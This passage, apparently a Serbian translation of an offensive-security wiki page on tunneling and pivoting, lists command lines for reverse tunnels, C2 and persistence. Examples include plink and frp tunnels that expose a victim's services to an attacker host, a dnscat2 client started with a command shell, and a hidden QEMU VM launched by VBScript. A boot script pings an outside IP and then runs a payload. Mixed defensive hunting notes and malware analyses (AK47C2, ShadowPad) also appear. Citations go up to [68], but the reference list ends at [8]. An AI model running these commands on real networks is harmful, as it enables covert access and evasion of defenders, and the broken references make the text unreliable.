Pošto će se ovaj binarni fajl izvršavati na računaru žrtve i predstavlja SSH klijent, otvorite SSH uslugu i port za obrnutu vezu; u nastavku se koristi `-R` za prosleđivanje lokalno dostupnog porta na računar napadača.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Pri kreiranju ili izmeni trajnih pravila `portproxy`, koristite kontekst sa dozvolama koje zahteva računar. Microsoft dokumentuje oblike komandi `v4tov4` za dodavanje, prikaz i brisanje koji se koriste u nastavku.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Postavljanje pravila `portproxy` putem zakazanog zadatka

Kada su dostupni administratorski akreditivi, izvršavanje zadatka na udaljenom računaru pomoću Planera zadataka može da instalira izvorno pravilo za prosleđivanje bez otpremanja namenski napravljenog releja. Na primer, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) može da podesi pivot koji osluškuje TCP/443 i prosleđuje vezu do interne SMB usluge.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Pravilo je trajno, zato ga pronađite komandom `netsh interface portproxy show v4tov4` i izričito uklonite nakon testiranja. Imajte na umu da `portproxy` omogućava samo prosleđivanje; zaštitni zid računara mora da dozvoljava i port na kom se osluškuje.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Прикривање порта условљено изворном адресом помоћу алата WinDivert

Уз администраторски приступ потребан за учитавање управљачког програма за пакете, имплант на Windows систему може да задржи слушање на високом локалном порту, а да изабраном контролеру представља постојећи сервисни порт. У описаном решењу заснованом на алату WinDivert, улазни филтер је подударао **и** јавни одредишни TCP порт и конфигурисану изворну IP адресу, преусмеравао одредиште на локални порт за ослушкивање бацкдора и мењао изворне портове одлазног саобраћаја у јавни сервисни порт. За разлику од `netsh portproxy` или општег [преусмеравања алатом PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), овај филтер оставља јавни порт доступним легитимном сервису за друге изворне адресе.<sup>[[68]](#references)</sup>

Имплант је проверавао да ли преусмерене везе садрже `0x11223344`; само подударне сесије стизале су до обраде команди. Preusmeravao je sesije koje se ne podudaraju na stvarnu uslugu na `127.0.0.1:<external_port>`, tako da pogrešan okidač ne mora da prekine rad usluge. Ovaj obrazac zahteva upravljački program, interni osluškivač, filtriranje izvora, **dvosmerno** preusmeravanje portova i ispravnu rezervnu putanju; preusmeravanje samo dolaznih paketa ne bi sačuvalo očekivani spoljni port u odgovorima.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP i Proxifier

Potrebno je da imate **RDP pristup sistemu**.\
Preuzimanje:

SocksOverRDP koristi dinamičke virtuelne kanale Remote Desktop-a za prenos SOCKS5 veze preko postojeće RDP sesije; klijentski dodatak osluškuje na `127.0.0.1:1080`, dok se serverska komponenta pokreće na RDP ciljnom računaru.<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 binarni fajlovi](https://github.com/nccgroup/SocksOverRDP/releases) - Ovaj alat koristi `Dynamic Virtual Channels` (`DVC`) funkcije Windows usluge Remote Desktop. DVC je zadužen za **tunelovanje paketa preko RDP veze**.
2. [Proxifier prenosivi binarni fajl](https://www.proxifier.com/download/#win-tab)

Na klijentskom računaru učitajte **`SocksOverRDP-Plugin.dll`** ovako:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Sada možemo da se **povežemo** sa **žrtvom** preko **RDP-a** koristeći **`mstsc.exe`**, i trebalo bi da dobijemo **upit** u kojem piše da je **SocksOverRDP dodatak omogućen** i da će **osluškivati** na **127.0.0.1:1080**.

**Povežite se** preko **RDP-a** i otpremite i pokrenite binarnu datoteku `SocksOverRDP-Server.exe` na računaru žrtve:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Sada proverite na svom računaru (napadača) da li port 1080 osluškuje:

```
netstat -antb | findstr 1080
```

Sada možete da koristite [**Proxifier**](https://www.proxifier.com/) za proksiranje saobraćaja kroz taj port.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Potraga za RDP virtuelnim kanalima

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) je još jedan tunel preko RDP virtuelnog kanala; podrazumevani naziv kanala je `rdp2tcp`, mada operator može da izabere drugačiji naziv.<sup>[[56]](#references)</sup> Kreiranje i zatvaranje kanala beleže se u `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` kao ID-jevi događaja **132** i **148**. Tražite `rdp2tcp` i retke nasumične nazive kanala, a zatim ih uporedite sa očekivanim kanalima, kao što su `XPSRD`, `cliprdr` i `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Proksiranje Windows GUI aplikacija

Windows GUI aplikacije mogu da koriste proksi za pristup mreži pomoću alata [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
U odeljku **Profile -> Proxy Servers** dodajte IP adresu i port SOCKS servera.\
U odeljku **Profile -> Proxification Rules** dodajte naziv programa koji želite da proksirate i veze ka IP adresama čiji saobraćaj želite da proksirate; pravila u Proxifier-u mogu da se odnose na aplikacije, odredišne hostove i portove.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Tuneliranje kroz NTLM proksi

Ranije pomenuti alat **Rpivot** može da prosleđuje saobraćaj kroz proksi koji koristi NTLM autentifikaciju. I **OpenVPN** može da usmerava saobraćaj kroz takav proksi kada je konfigurisan sa datotekom za autentifikaciju i metodom NTLMv2; ovo je prolazak kroz proksi, a ne zaobilaženje proksi autentifikacije.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm se autentifikuje na uzvodnim NTLM proksijima, otvara lokalne portove za osluškivanje i može da mapira lokalni port tunela na odredišnu uslugu; klijenti zatim mogu da koriste taj lokalni port.<sup>[[29]](#references)</sup>\
Na primer, za prosleđivanje porta 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Ako, na primer, podesite uslugu **SSH** na računaru žrtve da osluškuje na portu 443, možete da se povežete sa njom preko porta 2222 na računaru napadača.<sup>[[29]](#references)</sup>\
Možete da koristite i **meterpreter** koji se povezuje na localhost:443, dok napadač osluškuje na portu 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) je Microsoftov alat za izradu obrnutih proksija za .NET. Možete ga pronaći ovde: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS tuneliranje

### <span class="translation-source-anchor" id="iodine"></span>Јод

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine uspostavlja IPv4 tunel kroz DNS upite i koristi TUN interfejse; dokumentovano podešavanje zahteva privilegije potrebne za kreiranje tih interfejsa na oba kraja.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS prenos ima veće dodatno opterećenje nego direktni TCP i obično je spor; kroz ovaj tunel možete da uspostavite kompresovanu SSH vezu na sledeći način:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Преузмите га овде**](https://github.com/iagox86/dnscat2).

Dnscat2 успоставља шифровани командно-контролни канал преко DNS-а; наредбе сервера и клијента у наставку прате документовану употребу.<sup>[[32]](#references)</sup>

Ako umesto toga imate snimak **ekfiltracije putem nešifrovanog DNSCat-a**, pogledajte [DNSCat dekodiranje PCAP-a i oporavak toka](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Taj forenzički postupak ima drugačije preduslove od podešavanja šifrovanog tunela.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**У PowerShell-у**

Помоћу [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) можете покренути dnscat2 клијент у PowerShell-у; у датотеци README документовани су параметри команде `Start-Dnscat2` приказани у наставку.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Прослеђивање портова помоћу dnscat-а**

Интерактивна команда `listen` у Dnscat2 мапира локални слушалац на удаљени хост и порт.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Промена DNS-а у proxychains-у

Proxychains-ng пресреће динамички повезане TCP везе и не може да преноси UDP ни ICMP; проксирање DNS-а може да се конфигурише, па проверите инсталирану датотеку `proxychains.conf` и помоћни разрешивач уместо да претпостављате да се користи неки унапред задати јавни разрешивач. Застареле скрипте `proxyresolv` омогућавају избор разрешивача помоћу променљиве `PROXY_DNS_SERVER`; ако су вам потребна интерна имена, користите разрешивач доступан са посредне машине.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Тунели у Go-у

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Прилагођени DNS TXT / HTTP JSON C2 (AK47C2)

Актер Storm-2603 направио је **двоканални C2 („AK47C2“)** који злоупотребљава *само* одлазни саобраћај преко **DNS-а** и **обичне HTTP POST** захтеве – два протокола која се ретко блокирају у корпоративним мрежама.<sup>[[2]](#references)</sup>

1. **DNS режим (AK47DNS)**
   • Генерише насумични SessionID од 5 знакова (нпр. `H4T14`).  
   • Додаје `1` испред *захтева за задатке* или `2` испред *резултата* и спаја различита поља (заставице, SessionID, име рачунара).  
   • Свако поље је **шифровано помоћу XOR-а са ASCII кључем `VHBD@H`**, кодирано у хексадецималном формату и спојено тачкама – а на крају се додаје домен који контролише нападач:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Захтеви за **TXT** записе (и резервне **MG** записе) користе `DnsQuery()`.  
   • Када одговор премаши 0xFF бајтова, бацкдор **дели** податке на делове од 63 бајта и убацује маркере:
     `s<SessionID>t<TOTAL>p<POS>` како би C2 сервер могао да их поново поређа.

2. **HTTP режим (AK47HTTP)**
   • Формира JSON омотач:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Цео блок података се XOR-шифрује кључем `VHBD@H` → претвара у хексадецимални формат → шаље као тело захтева **`POST /`** са заглављем `Content-Type: text/plain`.
   • Одговор користи исти начин кодирања, а поље `cmd` се извршава помоћу `cmd.exe /c <command> 2>&1`.

Напомене за Blue Team
• Потражите необичне **TXT упите** чија је прва ознака дугачак хексадецимални низ и који се увек завршавају истим ретким доменом.  
• Константан XOR кључ праћен ASCII хексадецималним записом лако се открива помоћу YARA правила: `6?56484244?484` (`VHBD@H` у хексадецималном запису).  
• За HTTP, означите тела POST захтева са типом text/plain која садрже само хексадецималне знакове и чија је дужина вишекратник два.

{{#note}}
Канал ограничава сваку поддоменску ознаку на највише 63 октета, у складу са ограничењем DNS-а, али само поштовање протокола не чини га неприметним; ретки домени, дугачке хексадецималне ознаке и обим упита и даље су показатељи за детекцију.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMP тунеловање

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans документује тунел IPv4 преко ICMP-а који користи TUN уређај и ICMP echo захтеве; за подешавање су потребне привилегије довољне за креирање интерфејса.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Преузмите га овде**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng преноси TCP везе преко ICMP-а и користи опције `-p`, `-l`, `-r` и `-R`, приказане у наставку, за прокси, локални ослушкивач, одредишни хост и одредишни порт.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) је агент за излагање локалних мрежних услуга на интернету путем безбедног тунела; његов CLI документује HTTP, TCP и URL крајње тачке за датотеке, а назив хоста одштампане крајње тачке може да варира у зависности од крајње тачке и налога.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Instalacija

- Креирајте налог: https://ngrok.com/signup
- Преузимање клијента:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Основне употребе

**Документација:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Агент подржава и опције за потврду идентитета и TLS када су потребне.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Тунелирање TCP-а

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Излагање датотека путем HTTP-а

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Надгледање HTTP позива

_Корисно за XSS, SSRF, SSTI ..._\
Самостални агент подразумевано излаже свој интерфејс за инспекцију HTTP-а на `http://127.0.0.1:4040`; интерфејс је намењен HTTP саобраћају.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Тунелирање интерне HTTP услуге

Опција `--host-header=rewrite` преписује HTTP заглавље `Host` за узводну везу тако да одговара локалној услузи.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Једноставан пример конфигурације ngrok.yaml

Ово користи ngrok Agent Config v2; именовани тунели користе `proto` и `addr` и покрећу се командом `ngrok start`.<sup>[[42]](#references)</sup> Отвара 3 тунела:

- 2 TCP
- 1 HTTP са излагањем статичких датотека из /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft тунели за програмере

Microsoft Dev Tunnels може да објави локалну услугу засновану на TCP-у преко Microsoft-ове релејне инфраструктуре. CLI на хосту креира одлазни тунел, док команда `devtunnel connect` поново креира хостовани порт на клијенту; тунели подразумевано захтевају потврду идентитета, осим ако се контроле приступа намерно не ублаже.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Ovo može da izloži RDP preko `*.devtunnels.ms` bez otvaranja novog dolaznog osluškivača na perimetru. Može se kombinovati i sa tunelom RDP virtuelnog kanala kao što je `rdp2tcp`, čime se RDP sesija pretvara u pivot druge faze za proizvoljan TCP saobraćaj.<sup>[[58]](#references)</sup>

Radi pronalaženja pretnji, korelišite izvršavanje Dev Tunnels CLI-ja sa DNS/TLS saobraćajem ka `*.devtunnels.ms` i neočekivanim događajima RDP virtuelnog kanala. Autentifikovani tunel nije bezazlen samo zato što koristi relej u vlasništvu Microsofta.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Cloudflare tunel)

Konektor `cloudflared` za Cloudflare Tunnel uspostavlja odlazne veze; objavljene aplikacije mogu da usmeravaju HTTP, HTTPS, TCP, SSH i RDP, dok su brzi tuneli namenjeni HTTP razvoju.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Jednolinijska komanda za brzi tunel

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5 odredište (zastareli režim)

Zastarela zastavica `--socks5` govori alatu `cloudflared` da lokalno odredište koristi SOCKS5; ona ne pokreće lokalni SOCKS5 osluškivač. Za upravljani tunel, `originRequest.proxyType: socks` konfiguriše SOCKS5 obradu odredišta.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Trajni tuneli sa DNS-om

Lokalno upravljana konfiguracija tunela koristi ključeve malim slovima `tunnel`, `credentials-file` i `url`, kao što je prikazano ispod.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Pokrenite konektor:

```bash
cloudflared tunnel run mytunnel
```

Konektor uspostavlja odlazne veze i podrazumevano pregovara QUIC, uz prelazak na HTTP/2 ako je potrebno; nemojte pretpostavljati da svaka instalacija koristi TCP/443. Pokrenite ga samo sa privilegijama koje su potrebne za vašu instalaciju.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (brzi obrnuti proksi)

[`frp`](https://github.com/fatedier/frp) je Go obrnuti proksi koji podržava **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX i XTCP**. XTCP koristi P2P probijanje NAT-a, čiji uspeh zavisi od NAT-a. Od **v0.53.0** može da radi kao **SSH Tunnel Gateway**, pa ciljni računar može da koristi standardni OpenSSH klijent bez binarne datoteke `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Klasični obrnuti TCP tunel

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Korišćenje novog SSH prolaza (bez binarne datoteke frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Gornja komanda objavljuje port **8080** žrtvinog računara na adresi **attacker_ip:9000** pomoću standardnog OpenSSH klijenta, dok `frps` obezbeđuje prolaz.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>UDP povratne veze uz pomoć STUN-a

STUN Binding zahtevi poslati sa UDP soketa mogu da otkriju njegovu javnu IP adresu i port, dok periodični saobraćaj održava NAT mapiranje aktivnim. Javni STUN server nije relej za proizvoljne kontrolne pakete.<sup>[[60]](#references)</sup> U analiziranom dizajnu povratne veze isti UDP soket je zadržan za kratki kontrolni datagram, a zatim je korišćena *odvojena odlazna TCP veza* za preuzimanje i izvršavanje komandi nakon pristizanja okidača.<sup>[[59]](#references)</sup>

Da bi primio kontrolerov UDP paket, dizajn i dalje mora da podeli mapiranje sa tim kontrolerom i zadovolji politiku filtriranja NAT-a. Filtriranje zavisno od adrese ili porta može da prihvati odgovore sa STUN servera, a da odbaci pakete sa druge krajnje tačke.<sup>[[60]](#references)[[61]](#references)</sup> Putanja za pronalaženje druge strane analiziranog backdoor-a nije potvrđena, zato uspešni STUN odgovori sami po sebi ne dokazuju da je njegov kontrolni kanal dostupan.<sup>[[59]](#references)</sup> Za drugi protokol sa eksplicitnim pronalaženjem druge strane i rezervnim relejem, pogledajte [probijanje NAT-a za PPPP kamere](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Прикривени тунели засновани на виртуелним машинама помоћу QEMU-а

QEMU умрежавање у корисничком режиму не захтева root или администраторске привилегије за виртуелну мрежу, а `-netdev user,hostfwd=...` прослеђује TCP, UDP, или UNIX везе са хоста на гостујући систем.<sup>[[51]](#references)</sup> TrustedSec је документовао Tiny Core QEMU виртуелну машину и покушај обрнутог SSH тунела у инциденту у којем је EDR усмерен на хост могао да пропусти активност унутар гостујућег система.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Брза једнолинијска команда

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Команда изнад покреће гостујући систем **Tiny Core Linux** са 256 MiB меморије и qcow2 сликом диска; слика диска није диск смештен у RAM-у.
• Порт **2222/tcp** на Windows хосту транспарентно се прослеђује на **22/tcp** унутар гостујућег система.  
• Из угла нападача, циљ једноставно излаже порт 2222; све пакете који до њега стигну обрађује SSH сервер који ради у виртуелној машини.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Прикривено покретање преко VBScript-а

TrustedSec је у горе наведеном инциденту забележио покретање QEMU-а помоћу VBS-а и Tiny Core слике.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Покретањем скрипте помоћу `cscript.exe //B update.vbs` прозор остаје скривен.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Одржавање постојаности у гостујућем систему

Описани инцидент наводи одржавање постојаности у статлес Tiny Core гостујућем систему преко датотека `/opt/bootlocal.sh` и `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Сместите корисни терет у `/opt/123.out`  
2. Додајте у `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Додајте `home/tc` и `opt` у `/opt/filetool.lst` како би корисни терет при гашењу био упакован у `mydata.tgz`.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Разматрања у вези са телеметријом

• На хосту су и даље видљиви QEMU процес, qcow2 слика и сваки слушалац прослеђен са хоста.
• Скенирање процеса само на хосту можда неће прегледати процесе гостујућег система, али виртуелизација не гарантује избегавање детекције; мрежна телеметрија, телеметрија QEMU-а и слика диска и даље могу да открију активност.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Савети за одбрану

• Упозоравајте на **неочекиване бинарне датотеке QEMU/VirtualBox/KVM** у путањама у које корисници могу да уписују.  
• Блокирајте одлазне везе које потичу од `qemu-system*.exe`.  
• Потражите ретке портове у режиму слушања (2222, 10022, …) који почињу да слушају одмах након покретања QEMU-а.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>IIS/HTTP.sys релејни чворови преко `HttpAddUrl` (ShadowPad)

Check Point описује IIS модул ShadowPad-а као модул који компромитоване веб-сервере на периметру претвара у бекдор и релејне чворове везивањем URL префикса преко `HttpAddUrl`.<sup>[[3]](#references)</sup>

Исти извештај детаљно описује подразумеване вредности, џокер слушаоце, дешифровање пакета, релејне редове и телеметрију за отклањање грешака, сажете у наставку.<sup>[[3]](#references)</sup>

* **Подразумеване вредности конфигурације** – ако JSON конфигурација модула изостави вредности, модул користи уверљиве IIS подразумеване вредности (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Тако IIS одговара на безопасан саобраћај уз одговарајући визуелни идентитет.
* **Пресретање помоћу џокер знакова** – оператери задају листу URL префикса раздвојених тачка-зарезима (џокер знакови у имену хоста и путањи). Модул позива `HttpAddUrl` за сваки унос, па HTTP.sys усмерава захтеве који се подударају на злонамерни обрађивач; захтеви који се не подударају прелазе на уобичајено понашање IIS-а.
* **Шифровани први пакет** – прва два бајта тела захтева садрже почетну вредност за прилагођени 32-битни PRNG. Сваки наредни бајт се XOR-ује са генерисаним током кључа пре рашчлањивања протокола:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Оркестрација релеја** – модул одржава две листе: „сервере“ (узводне чворове) и „клијенте“ (низводне импланте). Уноси се уклањају ако се у року од приближно 30 секунди не прими сигнал за одржавање везе. Када обе листе садрже бар по један унос, упарује први исправан сервер са првим исправним клијентом и једноставно прослеђује бајтове између њихових сокета све док једна страна не затвори везу.
* **Телеметрија за отклањање грешака** – опционо бележење евидентира изворну IP адресу, одредишну IP адресу и укупан број прослеђених бајтова за сваки пар. Истражитељи су користили те трагове да реконструишу мрежу ShadowPad-а која се протезала преко више жртава.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Остали алати за проверу

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Скривање у сенци: прикривени тунели путем QEMU виртуелизације](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Пре ToolShell-а: истраживање претходних ransomware операција групе Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Unutar Ink Dragon-a: otkrivanje relejne mreže i unutrašnjeg rada prikrivene ofanzivne operacije](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Датотека README за Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Референтни водич за Nmap: заобилажење ограничења заштитног зида и IDS-а](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Упутство за ssh у OpenBSD-у](https://man.openbsd.org/ssh)
- [7] [Упутство за sshd_config у OpenBSD-у](https://man.openbsd.org/sshd_config)
- [8] [Белешке о издању OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
